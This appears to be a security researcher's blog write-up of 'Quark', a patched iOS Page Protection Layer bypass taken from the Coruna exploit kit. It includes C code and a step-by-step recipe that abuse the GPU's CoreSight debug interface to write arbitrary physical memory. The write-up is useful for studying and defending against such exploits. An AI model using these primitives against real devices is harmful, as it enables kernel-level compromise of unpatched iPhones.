---
title: "Quark: bypassing PPL through the eye of the debugger"
source: https://alfiecg.uk/2026/12/16/Quark
source_host: alfiecg.uk
clip_date: 2026-12-18T00:33:43+08:00
trace_id: 72206bf9-3490-44bb-9f9e-bbdc4dcf30b7
content_hash: 93b41eaf12aca44c303af0291906cd37f9dc22c4848ebfd0be89a3f7fcd34feb
status: synced
tags: []
series: null
feed_source: Alfie CG·iOS内核
ai_summary: null
ai_summary_style: null
images_status:
  total: 5
  succeeded: 5
  failed_urls: []
notion_page_id: 43975244-d011-815d-a803-e2d3ab5aba1c
ioc: null
---

## Introduction

In March 2026, Google's Threat Intelligence Group disclosed [Coruna](https://cloud.google.com/blog/topics/threat-intelligence/coruna-powerful-ios-exploit-kit), a 1-click exploit kit targeting iOS 13 - 17.2.1. Inside, it contained numerous WebKit exploits, kernel exploits and PPL/SPTM bypasses - full chains of exploits! It didn't take long for people to realise that the exploit kit was actively being served on a handful of websites identified by Google, which meant it was easy to capture samples for analysis. Within a couple of days, we had the original MachOs that contained the kernel exploits and PPL bypasses, so I started to take a look. Inside, I found many interesting bugs and exploits, but today I'd like to talk about 'Quark'. Quark is a PPL bypass for A12 and A13 devices, mitigated in iOS 16.6.

By March 21st, I had a full exploit for Quark after my analysis of the sample, which I [tweeted about](https://x.com/alfiecg_dev/status/2035414046103466000?s=20). At the bottom of this writeup, you can find a link to the original `quark.txt` file from which the hash in that tweet was derived.

I would like to preface this writeup by saying that it assumes a decent understanding of iOS exploitation and ARM terms. Page tables, MMIO, coprocessors and system registers all pop up throughout this writeup, so I would recommend conducting some research (i.e. checking out my other blog posts!) before reading if you're unfamiliar with these terms.

The source code for my reimplementation is available [here](https://github.com/alfiecg24/Quark).

## Background

## PPL

PPL stands for the Page Protection Layer. The PPL is a thin hypervisor that runs above the regular XNU kernel. Its aim is to protect important pages of memory from being modified by an attacker that has kernel read/write - PPL-protected pages are mapped read-only for XNU and read-write for the PPL. The PPL can only be invoked by going through a trampoline and transitioning into PPL mode, which means an attacker with a kernel PAC bypass can't just call functions in PPL mode.

The PPL's primary use case is to protect page tables and executable code from being modified by an attacker. Page tables are always PPL-protected, and important data such as entitlements, sandbox information and credentials are also protected by the PPL. This makes it more difficult to elevate privileges once you have kernel read/write primitives.

The PPL runs on the Application Processor (AP), so one could assume that coprocessors are off the hook, but this is not the case. Apple created the Device Address Resolution Table (DART), which essentially sits in front of a coprocessor and controls which physical address it has access to. The DART has its own set of page tables, which map allowed physical pages into the DART, to be made available to the coprocessor. This means that even with code execution on a coprocessor, and full control over its page tables, you still cannot compromise the AP. To maintain its integrity, the PPL is also in charge of configuring and managing DARTs for other coprocessors, and has the job of making sure that no sensitive memory is mapped into a DART at any point.

## AGX and uPPL

The AGX, or the GFX, is the graphics coprocessor (GPU) on Apple Silicon. Almost every coprocessor has a DART, or some variation of one, but the AGX is a rare exception to this rule. This is likely due to performance reasons: as the AGX needs access to a lot of memory for graphics processing, the overhead to go through the PPL on every mapping would be huge. Instead, it has its own hypervisor called the micro-PPL (or uPPL). It has a similar functionality to the PPL on the AP, where it essentially protects page tables and controls whether or not the AGX can access specific physical memory.

However, in principle, the AGX has nothing in hardware that prevents it from accessing PPL-protected memory. The uPPL runs in software, which means that if you can somehow coerce the AGX into doing a write while the uPPL is *not* running, you're off the hook - PPL is bypassed. This is the basis behind not only Quark, but at least one of the other PPL bypasses in Coruna, called Gallium, which was famously found as part of [Operation Triangulation](https://securelist.com/operation-triangulation-the-last-hardware-mystery/111669/), and re-exploited as [dmaFail](https://github.com/opa334/Dopamine/blob/2.x/Application/Dopamine/Exploits/dmaFail/dmaFail.c) in Dopamine. It abused a debug feature that allowed you to overwrite data in the AGX's L2 cache for arbitrary physical addresses. This is all done while the AGX is halted, and when the cache gets flushed, the new data is written back to the backing DRAM, which grants a PPL write primitive.

However, Quark is a little more interesting of an exploit. Let's get into it.

## Analysis

I did some reversing of the sample and was eventually able to locate the PPL bypasses, which are selected inside a generic PPL write function based on XNU version and SoC.

![kwrite\_ppl\_generic](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/f25e1f8c9533dfe2.png)

At the bottom, we can find the `quark_kwrite` function - by tracing the rest of the versioning logic, I was able deem that this is the exploit for Quark. Opening up that function revealed a messy decompilation that presented nothing immediately obvious.

![quark\_kwrite](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/a12c9d9e2f48099a.png)

However, something caught my eye - the line `v6 = 0x206000000LL;`. I know from previous work that `0x206000000` is a sort of base address for all MMIO relating to the AGX, so I renamed `v6` to `gfxBase`. `gfxBase` gets passed as a parameter to `sub_23058()`, so I had a starting point. Let's open that up in IDA.

By doing some additional reversing of the sample, I was able to find a function that maps an arbitrary (non-PPL) physical address into userspace. Then, looking back at `sub_23058()`, we can see it mapping some very interesting MMIO - AGX's DBGWRAP, CoreSight and power management registers! I promptly renamed the function to `quark_setup()`.

![quark\_setup](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/319266969bc65368.png)

DBGWRAP and CoreSight can be used to debug a processor purely via MMIO. We know this thanks to Brandon Azad's [KTRW](https://projectzero.google/2019/10/ktrw-journey-to-build-debuggable-iphone.html) - a KTRR bypass for A11 devices that abused the fact that CoreSight was left unlocked on the AP cores. Brandon was able to debug one of the other AP cores during execution of the reset vector and stop it from enabling KTRR. However, this bypass doesn't work on A12+, because CoreSight was disabled on these newer SoCs and the registers do not work. Still, there are other uses for some of the registers in these regions - for example, Gallium/dmaFail uses them to (un)halt the AGX.

So, this is very interesting. Let's look at `sub_232D4()`, called right after `quark_setup()`. Immediately, we can see that it begins reading and writing the MMIO it mapped inside `quark_setup()`. I reversed some of Quark's context structure and was thus able to name the `dbgwrap_(read|write)64_at_offset()` and `coresight_(read|write)32_at_offset()` functions, which lets us take a better look at `sub_232D4()`.

![sub\_232D4](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/667f6617da5ef719.png)

Two things immediately caught my eye. Firstly, the first calls to `dbgwrap_(read|write)64_at_offset()` look exactly like `ml_dbgwrap_halt_cpu()` - this code is halting the AGX core. But the main thing that I noticed was the magic `0xC5ACCE55` value. According to the [ARM documentation](https://developer.arm.com/documentation/ddi0379/a/Debug-Register-Reference/Management-registers/Lock-Access-Register--LAR-), this magic value can be written to a core's "Lock Access Register" to enable debugging on the core. This checks out with the sample code, because the offset of `4016` (or `0xFB0`) matches up to the ARM documentation:

> The LAR is register 1004, at offset 0xFB0.

I knew about this value from reading KTRW - you can see it [using the same magic value](https://github.com/googleprojectzero/ktrw/blob/4296481f94848e9a02ae89363ffd928e60a83366/ktrw_kext_loader/ktrr/ktrr_bypass.c#L214) to enable debugging on the AP core. At this point, I'm wondering if the CoreSight interface was left enabled on the AGX on some older devices - it looks like that's the case. Using KTRW as a reference, I was able to find the functions for reading and writing CPU registers, as well as executing arbitrary instructions while in debug state. I quickly wrote up a quick implementation to test on a real device and got the results I wanted to see on an A13 device. I could enter debug state and read and write CPU registers without any issues:

```makefile
AGX halted successfully!
Enabling AGX debugging...
AGX debugging enabled successfully
OSLAR unlocked successfully
X0: 0x4141414141414141
X1: 0x4242424242424242
X2: 0x4343434343434343
X3: 0x4444444444444444
X4: 0x4545454545454545
X5: 0x4646464646464646
X6: 0x4747474747474747
X7: 0x4848484848484848
OSLAR relocked
AGX debugging relocked
AGX unhalted successfully
Spinning...
```

But when I ran it on an A16 device:

```
AGX halted successfully!
Enabling AGX debugging...
AGX debugging enabled successfully
OSLAR unlocked successfully
<panic>
```

Wow - it seems like we can trivially get code execution on the AGX on A12 and A13 devices! By conducting further testing, I was able to confirm that this issue exists on A12 and A13 only; A15 also panics when trying to enter debug state, and A14 seems to enter debug state but won't let me execute instructions. Nonetheless, this is all super interesting. The fact it doesn't work on A15 and above explains why Coruna wasn't using this PPL bypass on newer versions. While I did reverse most of the bypass in Coruna, from here I'm not going to go any further into it. Instead, I will use public information alone to explain how to exploit this bug.

## Exploitation

At this point, I wanted to write a PPL bypass based on CoreSight. With KTRW and the ARM documentation to help, I begin to figure out exactly how all the DBGWRAP/CoreSight operations in Quark work. Thanks to the ARM documentation, I was able to match every relative MMIO offset to the corresponding CPU register. As each one of these registers has every field well documented by ARM, it was easy to figure out how everything worked, so let's dive in.

![CoreSight offsets](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/a4bfea0e9ce80bd4.png)

## Debug functionality

First of all, there is the ability to execute arbitrary instructions on the core while it's in debug state. This relies on the External Debug Instruction Transfer Register (EDITR) and the External Debug Status and Control Register (EDSCR). To execute an instruction, you write it into `EDITR`. Once it has been processed, it will be removed from `EDITR`, and you can detect this by reading the "Instruction Transfer Empty" field of `EDSCR`.

```c
bool dbgwrap_execute_instruction(uint32_t instruction) {
    // Write the instruction into EDITR
    if (coresight_write32_at_offset(CORESIGHT_OFFSET_EDITR, instruction)) {
        while (1) {
            uint32_t edscr = 0;
            if (!coresight_read32_at_offset(CORESIGHT_OFFSET_EDSCR, &edscr)) {
                return false;
            }
            // Wait for EDSCR.ITE
            if ((edscr & (EDSCR_ITE | EDSCR_ERR)) != 0) {
                // No error -> successful
                if ((edscr & EDSCR_ERR) == 0) {
                    return true;
                }
                // Error -> set the Clear Sticky Error flag
                coresight_reg32_mask(CORESIGHT_OFFSET_EDRCR, ~EDRCR_CSE, EDRCR_CSE);
                return false;
            }
        }
    }
    return false;
}
```

While the number of instructions you can execute in debug state is limited (e.g. you cannot execute a simple `STR` / `LDR` for memory accesses), there are enough available for us. We can execute `MOV`, `MSR` and `MRS` instructions just fine.

Next, we want to be able to read from and write to CPU registers. According to the ARM documentation, the `DBGDTR_EL0` register is a 64-bit register which is architecturally mapped to two CoreSight registers, EDDTRRX and EDDTRTX. We can use this to read any CPU register by moving it into `DBGDTR_EL0` and then reading the `EDDTRRX` and `EDDTRTX` MMIO registers.

```c
bool dbgwrap_read_register(uint8_t regnum, uint64_t *value) {
    // Move the register value into DBGDTR_EL0
    if (!dbgwrap_execute_instruction(0xD5130400 | regnum) // MSR DBGDTR_EL0, <Xt>
    || !dbgwrap_wait_for_exec()) {
        return false;
    }

    // Read the split value from EDDTRRX and EDDTRTX
    uint32_t eddtrrx = 0, eddtrtx = 0;
    if (!coresight_read32_at_offset(CORESIGHT_OFFSET_EDDTRRX, &eddtrrx)
    || !coresight_read32_at_offset(CORESIGHT_OFFSET_EDDTRTX, &eddtrtx)) {
        return false;
    }

    // Return the full, 64-bit value
    if (value) {
        *value = ((uint64_t)eddtrrx << 32) | eddtrtx;
        return true;
    }
    return false;
}
```

For writing to registers, we can simply do the inverse to set `DBGDTR_EL0`:

```c
bool dbgwrap_write_register(uint8_t regnum, uint64_t value) {
    // Write the value into DBGDTR_EL0
    if (!coresight_write32_at_offset(CORESIGHT_OFFSET_EDDTRTX, value >> 32)
    || !coresight_write32_at_offset(CORESIGHT_OFFSET_EDDTRRX, value & 0xFFFFFFFF)) {
        return false;
    }

    uint32_t edscr = 0;
    do {
        if (!coresight_read32_at_offset(CORESIGHT_OFFSET_EDSCR, &edscr)) {
            return false;
        }
    } while ((edscr & (EDSCR_RXFULL | EDSCR_ERR)) == 0);
    if (edscr & EDSCR_ERR) {
        coresight_reg32_mask(CORESIGHT_OFFSET_EDRCR, ~EDRCR_CSE, EDRCR_CSE);
        return false;
    }

    // Move the value into the register
    if (dbgwrap_execute_instruction(0xD5330400 | regnum)) { // MRS <Xt>, DBGDTR_EL0
        return true;
    }
    if (dbgwrap_execute_instruction(0xD5330400 | regnum)) { // MRS <Xt>, DBGDTR_EL0
        return true;
    }

    return false;
}
```

## Memory accesses

The next issue is that we can't execute `STR` or `LDR` instructions while in debug state. This means that we need to find another way to read from and write to arbitrary memory addresses. Inside the ARM documentation, I found [Memory access mode](https://developer.arm.com/documentation/ddi0487/maa/-Part-H-External-Debug/-Chapter-H4-The-Debug-Communication-Channel-and-Instruction-Transfer-Register/-H4-3-DCC-and-ITR-access-modes/-H4-3-2-Memory-access-mode), which provides an external debugger with the ability to read from and write to memory.

> When the PE is in Debug state, Memory access mode can be selected to accelerate word-aligned block reads or writes of memory by an external debugger. Memory access mode can be enabled only in Debug state, and no instructions can be issued directly by the debugger when in Memory access mode.

By writing a value to `EDDTRRX`, the CPU will essentially execute a `STR <EDDTRRX>, [X0], #4` instruction, which writes a 32-bit value to the address in X0 and then increments X0 by four. To perform an arbitrary write, we have to write the address to X0 via DBGWRAP, enable memory access mode by setting `EDSCR` and write the value to `EDDTRRX`.

```c
// Write the address to write into X0
dbgwrap_write_register(0, address);

// Unset and re-set EDSCR.MA, enables memory access mode
coresight_reg32_mask(CORESIGHT_OFFSET_EDSCR, ~EDSCR_MA, EDSCR_MA);

// Write the value to be written
coresight_write32_at_offset(CORESIGHT_OFFSET_EDDTRRX, value);

// Unset EDSCR.MA, disables memory access mode
coresight_reg32_mask(CORESIGHT_OFFSET_EDSCR, ~EDSCR_MA, 0);
```

Since we already have a PPL read primitive through our pre-existing kernel read/write primitives (remember, PPL memory is still readable by the XNU kernel), we only need to worry about a PPL write primitive. We just need to turn these memory accesses into controlled writes and we have a PPL bypass!

## Disabling the MMU

While we can perform an arbitrary write over CoreSight, how do we know which address to write to? Normally, virtual addresses are mapped to a corresponding physical address, but you cannot address memory by its physical address. You address by virtual address and the core's MMU is responsible for looking up the corresponding physical address in the page tables. But what if the MMU is turned off? In that case, all memory is addressed **by its physical address**. Furthermore, since the AGX has no DART, when its MMU is turned off, it has unrestricted access to **all physical memory**!

Bit 0 of the `SCTLR_EL1` register controls whether or not the MMU is turned on. Using the ability to execute arbitrary instructions allows me to read the value of `SCTLR_EL1` once the AGX is halted, check if the MMU is enabled and set the new `SCTLR_EL1` value if so to disable it. Now that the MMU is disabled, we have everything need to access PPL memory and perform an arbitrary physical write.

## Exiting debug state

Once we are finished with our exploit, we want to return the AGX to a non-debugged state, so that the system can continue to run normally. This is not immediately obvious, but there is actually an undocumented bit in the DBGWRAP register, [discovered during the development of KTRW](https://github.com/googleprojectzero/ktrw/blob/4296481f94848e9a02ae89363ffd928e60a83366/ktrw_kext_loader/ktrr/ktrr_bypass.c#L177), named `DBGWRAP_DBGRESTART`. By removing `DBGWRAP_DBGHALT` from the bits in the DBGWRAP register and then setting `DBGWRAP_DBGRESTART`, the core will unhalt, exit debug state and then restart.

## Arbitrary write

We can now perform an arbitrary 32-bit physical write by doing the following:

-   Halt the AGX
-   Enable debugging
-   Read `SCTLR_EL1` and check bit 0 (MMU enabled bit)
-   If MMU is enabled, unset bit 0 and set the new `SCTLR_EL1` value
-   Write the physical address to X0
-   Set `EDSCR.MA` to enable memory access mode
-   Write the 32-bit value to `EDDTRRX`
-   Unset `EDSCR.MA` to disable memory access mode
-   Execute a `DSB SY` instruction on the core to sync everything
-   Trigger a restart of the AGX core to exit debug state
-   Profit

That's it - a full PPL bypass based on the AGX's CoreSight interface being left accessible!

## Patch

Quark was made unreachable in iOS 16.6 without a prior PPL bypass. When Gallium was patched as part of Operation Triangulation, Apple put the entire debug MMIO range for the AGX (covering both the CoreSight and the DBGWRAP registers) behind `pmap-io-ranges`. This means that if we try to map these addresses into userspace using a physical address mapping primitive, the PPL/SPTM will first check if the address is within `pmap-io-ranges`, and panic the kernel if so.

However, the root-cause issue is unfixable without a hardware revision. As of A15, CoreSight is no longer enabled on the AGX core. Nonetheless, if you still want to mess around with this functionality on A12 and A13 devices, you can just... bring your own PPL bypass so that you can map the MMIO.

## Conclusion

I found Quark to be a very interesting exploit. Abusing such a fascinating hardware feature like CoreSight to compromise the PPL isn't something you see everyday. It's almost overkill - getting complete code execution on a coprocessor just to bypass an AP mitigation. Crazy!

`quark.txt` can be found [here](https://gist.githubusercontent.com/alfiecg24/da5c5c5e18ec312193532372877b3939/raw/bc1c14be449e08460d7c66e1491b38b7c392f57d/quark.txt).

Lastly, a couple of accreditations I feel are necessary:

-   [littlelailo](https://twitter.com/littlelailo) - helping with analysis, proof-reading this writeup and discussing a lot of ideas with me during my Coruna analysis
-   [Brandon Azad](https://github.com/bazad) - KTRW and its writeup (very helpful for CoreSight-related information)
-   [TheRealClarity](https://github.com/TheRealClarity), [wh1te4ever](https://github.com/wh1te4ever), [staturnz](https://github.com/staturnzz) and [Muirey03](https://github.com/Muirey03) - helping with analysis of the sample
-   ARM - helpful, detailed documentation
-   Google's Threat Intelligence Group - discovery and disclosure of Coruna
-   Coruna's developers - the exploits

There are plenty more goodies inside the Coruna samples, so perhaps there will be another blog post or two in the future on some of those. But for now, I hope this writeup has been interesting! As always, if you have any questions, please email me at [alfie@alfiecg.uk](mailto:alfie@alfiecg.uk) and I will try and get back to you ASAP.
